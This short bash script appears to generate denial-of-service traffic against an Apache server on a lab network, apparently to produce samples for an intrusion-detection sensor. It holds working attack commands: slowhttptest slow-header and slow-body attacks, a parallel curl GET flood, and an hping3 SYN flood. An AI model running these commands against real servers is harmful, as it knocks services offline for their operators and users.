#!/bin/bash
# S2 DoS against Apache on the lab victim only. $1 = variant, $2 = seconds.
# Intensity is capped (rate-limited SYN, bounded worker count) so the sensor on máy A keeps capturing.
T=10.10.10.20; D=${2:-90}
case "$1" in
  1) slowhttptest -H -c 400 -i 10 -r 100 -t GET -u http://$T/login.php -x 24 -p 3 -l $D ;;   # slow headers
  2) timeout $D bash -c "seq 1 1000000 | xargs -P 40 -I{} curl -s -o /dev/null -m 5 'http://$T/index.php?q={}&r='\$RANDOM" ;;  # GET flood
  3) slowhttptest -B -c 300 -i 10 -r 100 -s 8192 -t POST -u http://$T/login.php -x 10 -p 3 -l $D ;;  # slow body
  *) timeout $D hping3 -S -p 80 -i u2000 $T ;;   # rate-limited SYN flood
esac
